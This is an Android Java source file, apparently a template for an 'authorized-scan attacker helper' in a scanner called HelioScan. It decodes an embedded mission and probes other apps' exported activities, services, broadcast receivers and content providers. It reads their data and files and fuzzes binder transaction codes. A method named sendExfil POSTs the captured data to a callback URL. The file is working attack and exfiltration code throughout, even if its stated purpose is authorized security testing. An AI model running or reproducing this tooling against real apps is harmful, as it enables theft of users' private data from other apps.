package __PACKAGE__;

import android.app.Activity;
import android.content.ActivityNotFoundException;
import android.content.ComponentName;
import android.content.Intent;
import android.content.ServiceConnection;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.os.IBinder;
import android.os.Parcel;
import android.util.Base64;
import android.util.Log;

import org.json.JSONObject;
import org.json.JSONArray;

import java.io.FileNotFoundException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.Iterator;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.concurrent.TimeUnit;

/**
 * Generic authorized-scan attacker helper. Each generated helper embeds its
 * mission in Mission.BASE64, runs the exploit under its own UID, POSTs the
 * result to the HelioScan callback, and logs HELIOSCAN_PROBE_RESULT.
 */
public class ProbeActivity extends Activity {
    private static final String TAG = "HelioScanProbe";
    private static final String RESULT_PREFIX = "HELIOSCAN_PROBE_RESULT:";
    private final CountDownLatch bindLatch = new CountDownLatch(1);
    private volatile boolean bound = false;
    private volatile String bindError = null;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        JSONObject mission = new JSONObject();
        try {
            String raw = new String(Base64.decode(Mission.BASE64, Base64.NO_WRAP), "UTF-8");
            mission = new JSONObject(raw);
        } catch (Throwable ignored) {
            // Fall back to launch extras for backwards-compatible manual probes.
        }
        final JSONObject missionConfig = mission;
        Intent config = missionIntent(missionConfig);
        if (safe(config.getStringExtra("operation")).isEmpty()) config = getIntent();
        final Intent source = config;
        new Thread(new Runnable() {
            @Override
            public void run() {
                String result;
                try {
                    String operation = safe(source.getStringExtra("operation"));
                    if ("mission".equals(operation)) {
                        result = runMission(missionConfig);
                    } else {
                        result = runOperation(operation, source);
                    }
                } catch (Throwable throwable) {
                    result = error(throwable.getClass().getName() + ": " + throwable.getMessage());
                }
                sendExfil(missionConfig, result);
                Log.i(TAG, RESULT_PREFIX + result);
                runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        finish();
                    }
                });
            }
        }).start();
    }

    private String runOperation(String operation, Intent source) {
        if ("permission".equals(operation)) {
            return checkPermission(source.getStringExtra("permission"));
        } else if ("start_activity".equals(operation)) {
            return startActivityProbe(source);
        } else if ("start_service".equals(operation)) {
            return startServiceProbe(source);
        } else if ("send_broadcast".equals(operation)) {
            return sendBroadcastProbe(source);
        } else if ("query_provider".equals(operation)) {
            return queryProvider(source.getStringExtra("data"), source.getStringExtra("target_extras"));
        } else if ("call_provider".equals(operation)) {
            return callProvider(
                source.getStringExtra("data"),
                source.getStringExtra("action"),
                source.getStringExtra("target_extras_b64"),
                source.getStringExtra("target_extras")
            );
        } else if ("open_provider_file".equals(operation)) {
            return openProviderFile(source.getStringExtra("data"));
        } else if ("bind_service".equals(operation)) {
            return bindServiceProbe(source);
        } else if ("probe_service".equals(operation)) {
            return probeService(source);
        }
        return error("unsupported operation: " + operation);
    }

    private String runMission(JSONObject mission) {
        JSONArray steps = mission.optJSONArray("steps");
        if (steps == null || steps.length() == 0) {
            return error("mission steps are required");
        }
        JSONArray results = new JSONArray();
        boolean succeeded = true;
        int completed = 0;
        for (int index = 0; index < steps.length(); index += 1) {
            JSONObject step = steps.optJSONObject(index);
            if (step == null) continue;
            String operation = safe(step.optString("operation", ""));
            String stepResult;
            try {
                Intent source = missionStepIntent(step, results);
                stepResult = runOperation(operation, source);
            } catch (Throwable throwable) {
                stepResult = error(throwable.getClass().getName() + ": " + throwable.getMessage());
            }
            JSONObject parsed = null;
            try { parsed = new JSONObject(stepResult); } catch (Throwable ignored) { /* keep raw string */ }
            JSONObject entry = new JSONObject();
            try {
                entry.put("index", index + 1);
                entry.put("operation", operation);
                entry.put("result", parsed != null ? parsed : stepResult);
                results.put(entry);
            } catch (Throwable ignored) { /* ignore */ }
            completed += 1;
            if (missionStepFailed(operation, parsed, stepResult)) {
                succeeded = false;
                break;
            }
        }
        JSONObject root = new JSONObject();
        try {
            root.put("operation", "mission");
            root.put("succeeded", succeeded && completed == steps.length());
            root.put("completed", completed);
            root.put("planned", steps.length());
            root.put("steps", results);
            String excerpt = "";
            if (results.length() > 0) {
                JSONObject lastEntry = results.optJSONObject(results.length() - 1);
                JSONObject lastResult = lastEntry == null ? null : lastEntry.optJSONObject("result");
                if (lastResult != null) {
                    excerpt = lastResult.optString("excerpt", "");
                    if (excerpt.isEmpty()) excerpt = lastResult.optString("error", "");
                }
            }
            root.put("excerpt", excerpt);
        } catch (Throwable ignored) { /* ignore */ }
        return root.toString();
    }

    private boolean missionStepFailed(String operation, JSONObject result, String raw) {
        if (result == null) return true;
        if (result.optBoolean("security_exception", false) || result.optBoolean("not_found", false)) return true;
        if (result.has("error") && !result.isNull("error") && !safe(result.optString("error", "")).isEmpty()) return true;
        if ("query_provider".equals(operation)) return result.optInt("rows", 0) <= 0;
        if ("call_provider".equals(operation)) return !result.optBoolean("called", false) || !result.optBoolean("ok", true);
        if ("open_provider_file".equals(operation)) return !result.optBoolean("read", false);
        if ("start_activity".equals(operation) || "start_service".equals(operation) || "send_broadcast".equals(operation)) {
            return !result.optBoolean("started", false);
        }
        if ("probe_service".equals(operation) || "bind_service".equals(operation)) {
            return !result.optBoolean("bound", false);
        }
        if ("permission".equals(operation)) return !result.optBoolean("granted", false);
        return false;
    }

    private Intent missionStepIntent(JSONObject step, JSONArray priorResults) {
        Intent intent = new Intent();
        intent.putExtra("operation", resolveTemplate(safe(step.optString("operation", "")), priorResults));
        intent.putExtra("permission", resolveTemplate(safe(step.optString("permission", "")), priorResults));
        intent.putExtra("target_package", resolveTemplate(safe(step.optString("target_package", "")), priorResults));
        intent.putExtra("target_component", resolveTemplate(safe(step.optString("target_component", "")), priorResults));
        intent.putExtra("action", resolveTemplate(safe(step.optString("action", "")), priorResults));
        intent.putExtra("data", resolveTemplate(safe(step.optString("data", "")), priorResults));
        JSONObject extras = step.optJSONObject("extras");
        if (extras != null) {
            JSONObject resolved = new JSONObject();
            Iterator<String> keys = extras.keys();
            while (keys.hasNext()) {
                String key = keys.next();
                try {
                    Object value = extras.get(key);
                    if (value instanceof String) resolved.put(key, resolveTemplate((String) value, priorResults));
                    else resolved.put(key, value);
                } catch (Throwable ignored) { /* skip invalid extra */ }
            }
            intent.putExtra("target_extras", resolved.toString());
        }
        return intent;
    }

    private String resolveTemplate(String value, JSONArray priorResults) {
        if (value == null || value.isEmpty()) return safe(value);
        Matcher matcher = Pattern.compile("\\{\\{\\s*step(\\d+)\\.([A-Za-z0-9_.-]+)\\s*\\}\\}").matcher(value);
        StringBuffer output = new StringBuffer();
        while (matcher.find()) {
            String replacement = lookupStepValue(priorResults, Integer.parseInt(matcher.group(1)), matcher.group(2));
            matcher.appendReplacement(output, Matcher.quoteReplacement(replacement));
        }
        matcher.appendTail(output);
        return output.toString();
    }

    private String lookupStepValue(JSONArray priorResults, int stepNumber, String path) {
        int index = stepNumber - 1;
        if (index < 0 || index >= priorResults.length()) return "";
        JSONObject entry = priorResults.optJSONObject(index);
        JSONObject result = entry == null ? null : entry.optJSONObject("result");
        if (result == null) return "";
        String[] parts = path.split("\\.");
        JSONObject current = result;
        for (int partIndex = 0; partIndex < parts.length; partIndex += 1) {
            String part = parts[partIndex];
            boolean last = partIndex == parts.length - 1;
            if (last) {
                if (current.has(part) && !current.isNull(part)) return String.valueOf(current.opt(part));
                if ("id".equalsIgnoreCase(part) || "accountId".equalsIgnoreCase(part)) {
                    for (String fallback : new String[] {"_id", "id", "accountId"}) {
                        if (current.has(fallback) && !current.isNull(fallback)) return String.valueOf(current.opt(fallback));
                    }
                }
                return "";
            }
            JSONObject next = current.optJSONObject(part);
            if (next == null) return "";
            current = next;
        }
        return "";
    }

    private Intent missionIntent(JSONObject mission) {
        Intent intent = new Intent();
        intent.putExtra("operation", mission.optString("operation", ""));
        String permission = mission.optString("permission", "");
        if (permission.isEmpty()) {
            JSONArray permissions = mission.optJSONArray("permissions");
            if (permissions != null && permissions.length() > 0) permission = permissions.optString(0, "");
        }
        intent.putExtra("permission", permission);
        intent.putExtra("target_package", mission.optString("target_package", ""));
        intent.putExtra("target_component", mission.optString("target_component", ""));
        intent.putExtra("action", mission.optString("action", ""));
        intent.putExtra("data", mission.optString("data", ""));
        JSONObject extras = mission.optJSONObject("extras");
        if (extras != null) intent.putExtra("target_extras", extras.toString());
        return intent;
    }

    private void sendExfil(JSONObject mission, String result) {
        String callbackUrl = mission.optString("callback_url", "");
        if (callbackUrl.isEmpty()) return;
        HttpURLConnection connection = null;
        try {
            JSONObject payload = new JSONObject();
            payload.put("helper_package", getPackageName());
            payload.put("mission_id", mission.optString("mission_id", ""));
            payload.put("operation", mission.optString("operation", ""));
            payload.put("captured_at", System.currentTimeMillis());
            try {
                payload.put("probe", new JSONObject(result));
            } catch (Throwable ignored) {
                payload.put("probe_text", result);
            }
            byte[] bytes = payload.toString().getBytes("UTF-8");
            connection = (HttpURLConnection) new URL(callbackUrl).openConnection();
            connection.setRequestMethod("POST");
            connection.setConnectTimeout(5000);
            connection.setReadTimeout(10000);
            connection.setDoOutput(true);
            connection.setRequestProperty("Content-Type", "application/json");
            connection.setFixedLengthStreamingMode(bytes.length);
            OutputStream output = connection.getOutputStream();
            try {
                output.write(bytes);
                output.flush();
            } finally {
                output.close();
            }
            int code = connection.getResponseCode();
            Log.i(TAG, "HELIOSCAN_EXFIL_RESULT:" + code + ":" + mission.optString("mission_id", ""));
        } catch (Throwable error) {
            Log.i(TAG, "HELIOSCAN_EXFIL_RESULT:error:" + error.getClass().getName() + ":" + error.getMessage());
        } finally {
            if (connection != null) connection.disconnect();
        }
    }

    private String checkPermission(String permission) {
        if (permission == null || permission.isEmpty()) {
            return error("permission is required");
        }
        int granted = getPackageManager().checkPermission(permission, getPackageName());
        return "{\"operation\":\"permission\",\"permission\":\"" + esc(permission)
            + "\",\"granted\":" + (granted == 0) + "}";
    }

    private String startActivityProbe(Intent source) {
        Intent target = targetIntent(source);
        try {
            ComponentName resolved = target.resolveActivity(getPackageManager());
            startActivity(target);
            return "{\"operation\":\"start_activity\",\"started\":true,\"component\":\""
                + esc(componentName(target)) + "\",\"resolved_component\":\""
                + esc(resolved == null ? "" : resolved.flattenToShortString()) + "\"}";
        } catch (SecurityException exception) {
            return "{\"operation\":\"start_activity\",\"started\":false,\"security_exception\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        } catch (ActivityNotFoundException exception) {
            return "{\"operation\":\"start_activity\",\"started\":false,\"not_found\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        }
    }

    private String startServiceProbe(Intent source) {
        Intent target = targetIntent(source);
        try {
            ComponentName component = startService(target);
            return "{\"operation\":\"start_service\",\"started\":true,\"component\":\""
                + esc(component == null ? "" : component.flattenToShortString()) + "\"}";
        } catch (SecurityException exception) {
            return "{\"operation\":\"start_service\",\"started\":false,\"security_exception\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        }
    }

    private String sendBroadcastProbe(Intent source) {
        Intent target = targetIntent(source);
        try {
            sendBroadcast(target);
            return "{\"operation\":\"send_broadcast\",\"started\":true}";
        } catch (SecurityException exception) {
            return "{\"operation\":\"send_broadcast\",\"started\":false,\"security_exception\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        }
    }

    private String queryProvider(String data, String extrasJson) {
        if (data == null || data.isEmpty()) {
            return error("data URI is required");
        }
        String selection = null;
        if (extrasJson != null && !extrasJson.isEmpty()) {
            try {
                JSONObject extras = new JSONObject(extrasJson);
                if (extras.has("selection") && !extras.isNull("selection")) {
                    selection = extras.optString("selection", "");
                }
            } catch (Throwable ignored) { /* no selection */ }
        }
        Cursor cursor = null;
        try {
            cursor = getContentResolver().query(Uri.parse(data), null, selection, null, null);
            if (cursor == null) {
                return "{\"operation\":\"query_provider\",\"rows\":0,\"columns\":[]}";
            }
            StringBuilder columns = new StringBuilder();
            String[] names = cursor.getColumnNames();
            for (int index = 0; index < names.length; index += 1) {
                if (index > 0) {
                    columns.append(',');
                }
                columns.append('"').append(esc(names[index])).append('"');
            }
            int rows = cursor.getCount();
            StringBuilder excerpt = new StringBuilder();
            JSONObject values = new JSONObject();
            int shown = 0;
            boolean firstRow = true;
            while (cursor.moveToNext() && shown < 3) {
                if (firstRow) {
                    for (int index = 0; index < names.length; index += 1) {
                        try { values.put(names[index], cursor.getString(index)); } catch (Throwable ignored) { /* ignore */ }
                    }
                    firstRow = false;
                }
                for (int index = 0; index < names.length && index < 6; index += 1) {
                    if (index > 0) excerpt.append(" | ");
                    excerpt.append(names[index]).append('=').append(cursor.getString(index));
                }
                excerpt.append('\n');
                shown += 1;
            }
            String sample = excerpt.toString();
            if (sample.length() > 800) sample = sample.substring(0, 800) + "...";
            return "{\"operation\":\"query_provider\",\"rows\":" + rows
                + ",\"columns\":[" + columns + "]"
                + ",\"values\":" + values.toString()
                + ",\"excerpt\":\"" + esc(sample) + "\"}";
        } catch (SecurityException exception) {
            return "{\"operation\":\"query_provider\",\"rows\":0,\"security_exception\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        } finally {
            if (cursor != null) {
                cursor.close();
            }
        }
    }

    private String callProvider(String data, String method, String extrasB64, String extrasJson) {
        if (data == null || data.isEmpty()) {
            return error("data URI is required");
        }
        if (method == null || method.isEmpty()) {
            return error("provider method is required");
        }
        Bundle extras = new Bundle();
        try {
            if (extrasB64 != null && !extrasB64.isEmpty()) {
                extrasJson = new String(android.util.Base64.decode(extrasB64, android.util.Base64.NO_WRAP), "UTF-8");
            }
            if (extrasJson != null && !extrasJson.isEmpty()) {
                JSONObject json = new JSONObject(extrasJson);
                java.util.Iterator<String> keys = json.keys();
                while (keys.hasNext()) {
                    String key = keys.next();
                    Object value = json.get(key);
                    if (value instanceof Boolean) {
                        extras.putBoolean(key, (Boolean) value);
                    } else if (value instanceof Number) {
                        Number number = (Number) value;
                        String lower = key.toLowerCase();
                        if (lower.endsWith("id") || lower.endsWith("_id")) {
                            extras.putLong(key, number.longValue());
                        } else if (lower.equals("amount") || lower.equals("count") || lower.equals("limit") || lower.equals("quantity")) {
                            extras.putInt(key, number.intValue());
                        } else if (value instanceof Double || value instanceof Float) {
                            extras.putDouble(key, number.doubleValue());
                        } else {
                            extras.putLong(key, number.longValue());
                        }
                    } else {
                        String text = String.valueOf(value);
                        String lower = key.toLowerCase();
                        if (text.matches("-?\\d+")) {
                            if (lower.endsWith("id") || lower.endsWith("_id")) {
                                extras.putLong(key, Long.parseLong(text));
                                continue;
                            }
                            if (lower.equals("amount") || lower.equals("count") || lower.equals("limit") || lower.equals("quantity")) {
                                extras.putInt(key, Integer.parseInt(text));
                                continue;
                            }
                        }
                        extras.putString(key, text);
                    }
                }
            }
        } catch (Exception exception) {
            return error("extras must be valid JSON: " + exception.getMessage());
        }
        try {
            Bundle response = getContentResolver().call(Uri.parse(data), method, null, extras);
            JSONObject root = new JSONObject();
            JSONObject values = new JSONObject();
            StringBuilder excerpt = new StringBuilder();
            boolean ok = true;
            if (response != null) {
                for (String key : response.keySet()) {
                    Object value = response.get(key);
                    values.put(key, value == null ? JSONObject.NULL : value);
                    if (excerpt.length() > 0) excerpt.append(" | ");
                    excerpt.append(key).append('=').append(value);
                }
                if (response.containsKey("ok")) ok = response.getBoolean("ok");
            }
            root.put("operation", "call_provider");
            root.put("called", true);
            root.put("method", method);
            root.put("ok", ok);
            root.put("result", values);
            String sample = excerpt.toString();
            if (sample.length() > 800) sample = sample.substring(0, 800) + "...";
            root.put("excerpt", sample);
            return root.toString();
        } catch (SecurityException exception) {
            return "{\"operation\":\"call_provider\",\"called\":false,\"security_exception\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        } catch (Throwable throwable) {
            return error(throwable.getClass().getName() + ": " + throwable.getMessage());
        }
    }

    private String openProviderFile(String data) {
        if (data == null || data.isEmpty()) {
            return error("data URI is required");
        }
        InputStream input = null;
        try {
            input = getContentResolver().openInputStream(Uri.parse(data));
            if (input == null) {
                return "{\"operation\":\"open_provider_file\",\"read\":false,\"bytes\":0}";
            }
            byte[] buffer = new byte[2048];
            int total = 0;
            int read;
            while (total < buffer.length && (read = input.read(buffer, total, buffer.length - total)) > 0) {
                total += read;
            }
            String excerpt = new String(buffer, 0, total, "UTF-8");
            return "{\"operation\":\"open_provider_file\",\"read\":true,\"bytes\":" + total
                + ",\"excerpt\":\"" + esc(excerpt) + "\"}";
        } catch (SecurityException exception) {
            return "{\"operation\":\"open_provider_file\",\"read\":false,\"security_exception\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        } catch (FileNotFoundException exception) {
            return "{\"operation\":\"open_provider_file\",\"read\":false,\"not_found\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        } catch (Throwable throwable) {
            return error(throwable.getClass().getName() + ": " + throwable.getMessage());
        } finally {
            if (input != null) {
                try { input.close(); } catch (Exception ignored) { /* ignore */ }
            }
        }
    }

    private String bindServiceProbe(Intent source) {
        Intent target = targetIntent(source);
        ServiceConnection connection = new ServiceConnection() {
            @Override
            public void onServiceConnected(ComponentName name, IBinder service) {
                bound = true;
                bindLatch.countDown();
            }

            @Override
            public void onServiceDisconnected(ComponentName name) {
                bound = false;
            }

            @Override
            public void onNullBinding(ComponentName name) {
                bindError = "null binding";
                bindLatch.countDown();
            }
        };
        boolean requested;
        try {
            requested = bindService(target, connection, BIND_AUTO_CREATE);
        } catch (SecurityException exception) {
            return "{\"operation\":\"bind_service\",\"bound\":false,\"requested\":false,\"security_exception\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        }
        if (!requested) {
            return "{\"operation\":\"bind_service\",\"bound\":false,\"requested\":false}";
        }
        boolean connected = false;
        try {
            connected = bindLatch.await(5, TimeUnit.SECONDS);
        } catch (InterruptedException exception) {
            Thread.currentThread().interrupt();
        }
        try {
            unbindService(connection);
        } catch (Exception ignored) {
            // The binding may already have been torn down.
        }
        String errorPart = bindError == null ? "" : ",\"error\":\"" + esc(bindError) + "\"";
        return "{\"operation\":\"bind_service\",\"bound\":" + (connected && bound)
            + ",\"requested\":true" + errorPart + "}";
    }

    private String probeService(Intent source) {
        Intent target = targetIntent(source);
        List<String> probeValues = new ArrayList<>();
        String extrasJson = safe(source.getStringExtra("target_extras"));
        if (!extrasJson.isEmpty()) {
            try {
                JSONObject extras = new JSONObject(extrasJson);
                String configured = safe(extras.optString("probe_key", ""));
                if (!configured.isEmpty() && !probeValues.contains(configured)) probeValues.add(configured);
                String keysRaw = safe(extras.optString("probe_keys", ""));
                if (!keysRaw.isEmpty()) {
                    try {
                        JSONArray keys = new JSONArray(keysRaw);
                        for (int index = 0; index < keys.length() && probeValues.size() < 8; index += 1) {
                            String key = safe(keys.optString(index, ""));
                            if (!key.isEmpty() && !probeValues.contains(key)) probeValues.add(key);
                        }
                    } catch (Throwable ignored) {
                        for (String part : keysRaw.split("[,\n]")) {
                            String key = safe(part);
                            if (!key.isEmpty() && !probeValues.contains(key) && probeValues.size() < 8) probeValues.add(key);
                        }
                    }
                }
            } catch (Throwable ignored) { /* keep default */ }
        }
        if (probeValues.isEmpty()) probeValues.add("HELIOSCAN_PROBE");
        final List<String> binderArgs = probeValues;
        final IBinder[] remote = new IBinder[1];
        ServiceConnection connection = new ServiceConnection() {
            @Override
            public void onServiceConnected(ComponentName name, IBinder service) {
                remote[0] = service;
                bound = true;
                bindLatch.countDown();
            }

            @Override
            public void onServiceDisconnected(ComponentName name) {
                bound = false;
            }

            @Override
            public void onNullBinding(ComponentName name) {
                bindError = "null binding";
                bindLatch.countDown();
            }
        };
        boolean requested;
        try {
            requested = bindService(target, connection, BIND_AUTO_CREATE);
        } catch (SecurityException exception) {
            return "{\"operation\":\"probe_service\",\"bound\":false,\"requested\":false,\"security_exception\":true,\"error\":\""
                + esc(exception.getMessage()) + "\"}";
        }
        if (!requested) {
            return "{\"operation\":\"probe_service\",\"bound\":false,\"requested\":false}";
        }
        try {
            bindLatch.await(5, TimeUnit.SECONDS);
        } catch (InterruptedException exception) {
            Thread.currentThread().interrupt();
        }
        if (!bound || remote[0] == null) {
            try { unbindService(connection); } catch (Exception ignored) { /* ignore */ }
            return "{\"operation\":\"probe_service\",\"bound\":false,\"requested\":true"
                + (bindError == null ? "" : ",\"error\":\"" + esc(bindError) + "\"")
                + "}";
        }
        IBinder service = remote[0];
        String descriptor = "";
        boolean ping = false;
        try { descriptor = safe(service.getInterfaceDescriptor()); } catch (Throwable ignored) { /* ignore */ }
        try { ping = service.pingBinder(); } catch (Throwable ignored) { /* ignore */ }
        JSONArray transactions = new JSONArray();
        boolean denied = false;
        for (String binderArg : binderArgs) {
            for (int code = 1; code <= 20 && !denied; code += 1) {
                Parcel data = Parcel.obtain();
                Parcel reply = Parcel.obtain();
                JSONObject tx = new JSONObject();
                try {
                    tx.put("code", code);
                    tx.put("probe_key", binderArg);
                    data.writeInterfaceToken(descriptor.isEmpty() ? "android.os.IBinder" : descriptor);
                    data.writeString(binderArg);
                    data.writeInt(1);
                    boolean transacted = service.transact(code, data, reply, 0);
                    tx.put("transacted", transacted);
                    tx.put("reply_size", reply.dataSize());
                    boolean hadException = false;
                    try { reply.readException(); } catch (Throwable exception) {
                        hadException = true;
                        tx.put("exception", exception.getClass().getName() + ": " + exception.getMessage());
                    }
                    String excerpt = printable(reply.marshall(), 240);
                    tx.put("reply_excerpt", excerpt);
                    // Parcel headers contain zero/non-printable bytes represented as
                    // dots; exception messages and framework parse errors are not
                    // returned application data.
                    String compactExcerpt = excerpt.replace(".", "").trim();
                    if (!hadException
                        && compactExcerpt.length() >= 4
                        && !compactExcerpt.matches("(?is).*(Bad magic number for Bundle|Unknown URI type|BadParcelableException|IllegalArgumentException|IllegalStateException|SecurityException|RemoteException).*")) {
                        tx.put("data_returned", true);
                    }
                } catch (SecurityException exception) {
                    try {
                        tx.put("security_exception", true);
                        tx.put("error", exception.getClass().getName() + ": " + exception.getMessage());
                    } catch (Throwable ignored) { /* ignore */ }
                    transactions.put(tx);
                    denied = true;
                    break;
                } catch (Throwable throwable) {
                    try { tx.put("error", throwable.getClass().getName() + ": " + throwable.getMessage()); } catch (Throwable ignored) { /* ignore */ }
                } finally {
                    try { reply.recycle(); } catch (Throwable ignored) { /* ignore */ }
                    try { data.recycle(); } catch (Throwable ignored) { /* ignore */ }
                }
                try {
                    if (tx.optBoolean("transacted", false) || tx.optBoolean("data_returned", false)
                        || tx.has("error") || tx.has("security_exception") || tx.has("exception")) {
                        transactions.put(tx);
                    }
                } catch (Throwable ignored) { /* ignore */ }
            }
            if (denied) break;
        }
        try { unbindService(connection); } catch (Exception ignored) { /* ignore */ }
        JSONObject root = new JSONObject();
        try {
            root.put("operation", "probe_service");
            root.put("bound", true);
            root.put("requested", true);
            root.put("descriptor", descriptor);
            root.put("ping", ping);
            root.put("transactions", transactions);
        } catch (Throwable ignored) { /* ignore */ }
        return root.toString();
    }

    private static String printable(byte[] bytes, int max) {
        if (bytes == null) return "";
        StringBuilder builder = new StringBuilder();
        int limit = Math.min(bytes.length, max);
        for (int index = 0; index < limit; index += 1) {
            int value = bytes[index] & 0xff;
            builder.append(value >= 32 && value < 127 ? (char) value : '.');
        }
        return builder.toString();
    }

    private Intent targetIntent(Intent source) {
        Intent target = new Intent();
        String targetPackage = safe(source.getStringExtra("target_package"));
        String targetComponent = safe(source.getStringExtra("target_component"));
        String action = safe(source.getStringExtra("action"));
        String data = safe(source.getStringExtra("data"));
        if (!targetComponent.isEmpty()) {
            String[] parts = targetComponent.split("/", 2);
            if (parts.length == 2) {
                String className = parts[1];
                if (className.startsWith(".")) {
                    className = parts[0] + className;
                }
                target.setComponent(new ComponentName(parts[0], className));
            }
        } else if (!targetPackage.isEmpty()) {
            target.setPackage(targetPackage);
        }
        if (!action.isEmpty()) {
            target.setAction(action);
        }
        if (!data.isEmpty()) {
            target.setData(Uri.parse(data));
        }
        String extras = safe(source.getStringExtra("target_extras"));
        if (!extras.isEmpty()) {
            try {
                JSONObject json = new JSONObject(extras);
                Iterator<String> keys = json.keys();
                while (keys.hasNext()) {
                    String key = keys.next();
                    Object value = json.get(key);
                    if (value instanceof Boolean) {
                        target.putExtra(key, (Boolean) value);
                    } else if (value instanceof Integer) {
                        target.putExtra(key, (Integer) value);
                    } else if (value instanceof Long) {
                        target.putExtra(key, (Long) value);
                    } else if (value instanceof Double) {
                        target.putExtra(key, (Double) value);
                    } else {
                        target.putExtra(key, String.valueOf(value));
                    }
                }
            } catch (Exception ignored) {
                // Ignore malformed extras; the probe still runs.
            }
        }
        return target;
    }

    private String componentName(Intent intent) {
        ComponentName component = intent.getComponent();
        return component == null ? "" : component.flattenToShortString();
    }

    private static String safe(String value) {
        return value == null ? "" : value;
    }

    private static String esc(String value) {
        if (value == null) {
            return "";
        }
        return value.replace("\\", "\\\\")
            .replace("\"", "\\\"")
            .replace("\n", "\\n")
            .replace("\r", "\\r");
    }

    private static String error(String message) {
        return "{\"error\":\"" + esc(message) + "\"}";
    }
}
